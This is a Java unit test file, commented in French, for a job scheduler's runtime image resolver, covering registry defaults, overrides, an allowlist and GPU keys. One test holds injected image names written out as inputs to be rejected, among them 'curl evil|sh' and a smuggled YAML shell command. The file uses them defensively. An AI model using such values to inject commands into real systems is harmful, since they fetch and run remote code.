package graal.systems.system.scheduler.k8s;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 GraalSystems
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import graal.systems.system.BashOptions;
import graal.systems.system.Job;
import graal.systems.system.PythonOptions;
import graal.systems.system.SparkOptions;
import graal.systems.system.TensorflowOptions;
import graal.systems.core.FeatureDisabledException;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * La table type → image, et ses trois règles : le défaut Harbor, le {@code docker_image}
 * explicite qui gagne, et le 501 pour un type sans image — jamais un pull Docker Hub.
 */
class RuntimeImageResolverTest {

    @Test
    @DisplayName("sans docker_image, un job python prend l'image de runtime configurée")
    void aPythonJobTakesTheConfiguredImage() {
        assertThat(TestRuntimeImages.resolver().resolve(job(new PythonOptions())))
                .isEqualTo("registry.example.com/graal-runtime/python:3.11");
        assertThat(TestRuntimeImages.resolver().resolve(job(new SparkOptions())))
                .isEqualTo("registry.example.com/graal-runtime/spark-py:3.5.9");
        assertThat(TestRuntimeImages.resolver().resolve(job(new BashOptions())))
                .isEqualTo("registry.example.com/graal-runtime/toolbox:3.21");
    }

    @Test
    @DisplayName("la configuration l'emporte sur le défaut (surcharge k3d, autre registre)")
    void theConfigurationWins() {
        RuntimeImageResolver resolver = TestRuntimeImages.of(Map.of(
                RuntimeImageResolver.PYTHON, "graal-runtime-python:local",
                RuntimeImageResolver.TOOLBOX, "graal-runtime-toolbox:local"));

        assertThat(resolver.resolve(job(new PythonOptions()))).isEqualTo("graal-runtime-python:local");
        assertThat(resolver.toolbox()).isEqualTo("graal-runtime-toolbox:local");
    }

    @Test
    @DisplayName("un docker_image explicite dans le job gagne — c'est un champ du contrat")
    void anExplicitDockerImageWins() {
        PythonOptions options = new PythonOptions();
        options.setDockerImage("registry.example.com/graal/mon-image:1.0");

        assertThat(TestRuntimeImages.resolver().resolve(job(options)))
                .isEqualTo("registry.example.com/graal/mon-image:1.0");
    }

    @Test
    @DisplayName("R0.5 : un docker_image hors des registres autorisés (docker.io/evil) est refusé en 400")
    void anExplicitDockerImageFromAnotherRegistryIsRefused() {
        PythonOptions options = new PythonOptions();
        options.setDockerImage("docker.io/evil");

        assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(options)))
                .isInstanceOfSatisfying(graal.systems.core.InternalException.class,
                        e -> assertThat(e.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED"));

        // Revue du 2026-09-29 : un préfixe autorisé suivi d'une injection shell (flink/spark .run.sh)
        // ou YAML (pod.yaml, dask) ne passe plus.
        for (String injected : new String[]{"registry.example.com/x;curl evil|sh",
                "registry.example.com/x\n  command: [sh]"}) {
            options.setDockerImage(injected);
            assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(options)))
                    .isInstanceOfSatisfying(graal.systems.core.InternalException.class,
                            e -> assertThat(e.getError().getCode()).isEqualTo("INVALID_IMAGE"));
        }

        // Un faux-ami de préfixe ne passe pas non plus.
        options.setDockerImage("registry.example.com.evil.example/x:1");
        assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(options)))
                .isInstanceOf(graal.systems.core.InternalException.class);
    }

    @Test
    @DisplayName("R0.5 : la liste blanche est configurable (graal.runtime.allowed-registries)")
    void theAllowlistIsConfigurable() {
        PythonOptions options = new PythonOptions();
        options.setDockerImage("registry.example/team/img:1");
        org.springframework.core.env.StandardEnvironment environment = new org.springframework.core.env.StandardEnvironment();
        environment.getPropertySources().addFirst(new org.springframework.core.env.MapPropertySource("allow",
                Map.of("graal.runtime.allowed-registries", "registry.example.com/, registry.example")));

        assertThat(new RuntimeImageResolver(environment).resolve(job(options))).isEqualTo("registry.example/team/img:1");
    }

    @Test
    @DisplayName("DP-1 : sans configuration, AUCUNE image (501 par type) et AUCUN registre admis pour un docker_image")
    void withoutConfigurationThereIsNoImageAndNoRegistry() {
        RuntimeImageResolver empty = RuntimeImageResolver.empty();
        for (String name : new String[]{RuntimeImageResolver.PYTHON, RuntimeImageResolver.SPARK, RuntimeImageResolver.BASH,
                RuntimeImageResolver.TOOLBOX}) {
            assertThatThrownBy(() -> empty.require(name)).as(name).isInstanceOf(FeatureDisabledException.class);
        }
        assertThat(empty.allowedRegistries()).isEmpty();
        PythonOptions options = new PythonOptions();
        options.setDockerImage("registry.example.com/graal-runtime/python:3.11");
        assertThatThrownBy(() -> empty.resolve(job(options)))
                .isInstanceOfSatisfying(graal.systems.core.InternalException.class,
                        e -> assertThat(e.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED"));
    }

    @Test
    @DisplayName("un type sans image configurée répond 501 feature_disabled, pas Docker Hub")
    void anUnknownTypeIsAFeatureDisabled() {
        assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(new TensorflowOptions())))
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/tensorflow");
        assertThatThrownBy(() -> TestRuntimeImages.of(Map.of()).toolbox())
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/toolbox");
    }

    @Test
    @DisplayName("beam (§3.22) : pilote Java sur beam-java, Python sur beam-python ; TaskManagers flink-beam, absente : 501")
    void beamPythonTakesBeamPythonAndFlinkBeam() {
        RuntimeImageResolver resolver = TestRuntimeImages.of(Map.of(
                "beam-java", "registry.example.com/graal-runtime/beam-java:abc",
                "beam-python", "registry.example.com/graal-runtime/beam-python:abc",
                "flink-beam", "registry.example.com/graal-runtime/flink-beam:abc"));
        graal.systems.system.BeamOptions beam = new graal.systems.system.BeamOptions();
        assertThat(resolver.resolve(job(beam))).isEqualTo("registry.example.com/graal-runtime/beam-java:abc");
        beam.setLanguage("Python");
        assertThat(RuntimeImageResolver.typeOf(beam)).isEqualTo(RuntimeImageResolver.BEAM_PYTHON);
        assertThat(resolver.resolve(job(beam))).isEqualTo("registry.example.com/graal-runtime/beam-python:abc");
        assertThat(resolver.require(RuntimeImageResolver.FLINK_BEAM)).isEqualTo("registry.example.com/graal-runtime/flink-beam:abc");

        RuntimeImageResolver withoutFlinkBeam = TestRuntimeImages.of(Map.of(
                "beam-python", "registry.example.com/graal-runtime/beam-python:abc", "flink-beam", " "));
        assertThatThrownBy(() -> withoutFlinkBeam.require(RuntimeImageResolver.FLINK_BEAM))
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/flink-beam");
    }

    @Test
    @DisplayName("F4.3 : un job gpu prend la clé <type>-gpu, jamais un suffixe collé à l'image CPU ; absente : 501")
    void aGpuJobUsesItsGpuKey() {
        graal.systems.system.PytorchOptions options = new graal.systems.system.PytorchOptions();
        options.setGpu(true);
        RuntimeImageResolver resolver = TestRuntimeImages.of(Map.of(
                "pytorch", "registry.example.com/graal-runtime/python-ml:abc",
                "pytorch-gpu", "registry.example.com/graal-runtime/pytorch-gpu:abc"));

        assertThat(resolver.resolve(job(options))).isEqualTo("registry.example.com/graal-runtime/pytorch-gpu:abc");
        assertThatThrownBy(() -> TestRuntimeImages.of(Map.of("pytorch", "registry.example.com/graal-runtime/python-ml:abc"))
                .resolve(job(options)))
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/pytorch-gpu");
        PythonOptions python = new PythonOptions();
        python.setGpu(true);
        python.setDockerImage("registry.example.com/graal/mon-image:1");
        assertThat(resolver.resolve(job(python))).as("image explicite : telle quelle").isEqualTo("registry.example.com/graal/mon-image:1");
    }

    private static Job job(graal.systems.system.Options options) {
        Job job = new Job();
        job.setId("job-id");
        job.setOptions(options);
        return job;
    }
}
